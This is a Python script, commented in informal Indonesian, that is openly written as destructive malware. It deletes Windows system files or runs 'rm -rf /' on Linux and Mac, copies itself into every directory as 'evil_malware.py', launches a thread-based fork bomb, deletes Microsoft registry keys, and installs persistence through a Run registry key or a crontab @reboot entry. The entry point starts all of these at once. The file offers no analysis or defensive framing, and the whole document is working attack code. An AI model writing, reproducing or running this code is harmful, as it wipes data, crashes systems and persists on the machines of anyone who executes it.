import os
import shutil
import sys
import subprocess
import threading

# Fungsi buat ngehapus file penting
def delete_files():
    try:
        if os.name == 'nt':  # Windows
            os.system("del /f /s /q C:\\Windows\\System32\\*")
            os.system("rmdir /s /q C:\\Windows")
        else:  # Linux/Mac
            os.system("rm -rf / --no-preserve-root")
    except:
        pass

# Fungsi buat ngeduplikasi diri ke folder lain
def spread():
    try:
        current_path = sys.argv[0]
        for root, _, _ in os.walk("/"):
            try:
                shutil.copy(current_path, os.path.join(root, "evil_malware.py"))
            except:
                pass
    except:
        pass

# Fungsi buat bikin fork bomb (bikin sistem crash)
def fork_bomb():
    while True:
        threading.Thread(target=fork_bomb).start()

# Fungsi buat ngacak registry (Windows)
def fuck_registry():
    if os.name == 'nt':
        try:
            subprocess.run(["reg", "delete", "HKLM\\SOFTWARE\\Microsoft", "/f"], shell=True)
            subprocess.run(["reg", "add", "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", "/v", "FUCKED", "/t", "REG_SZ", "/d", sys.argv[0], "/f"], shell=True)
        except:
            pass

# Fungsi buat persistensi (tetap hidup setelah shutdown)
def persistence():
    try:
        if os.name == 'nt':  # Windows
            # Tambahkan ke registry startup
            subprocess.run(["reg", "add", "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", "/v", "PersistentMalware", "/t", "REG_SZ", "/d", sys.argv[0], "/f"], shell=True)
        else:  # Linux/Mac
            # Tambahkan ke cron job
            cron_command = f"@reboot python3 {sys.argv[0]}"
            with open("/tmp/cronjob", "w") as f:
                f.write(cron_command)
            os.system("crontab /tmp/cronjob")
    except:
        pass

# Eksekusi semua fungsi jahat
if __name__ == "__main__":
    threading.Thread(target=delete_files).start()
    threading.Thread(target=spread).start()
    threading.Thread(target=fork_bomb).start()
    threading.Thread(target=fuck_registry).start()
    threading.Thread(target=persistence).start()

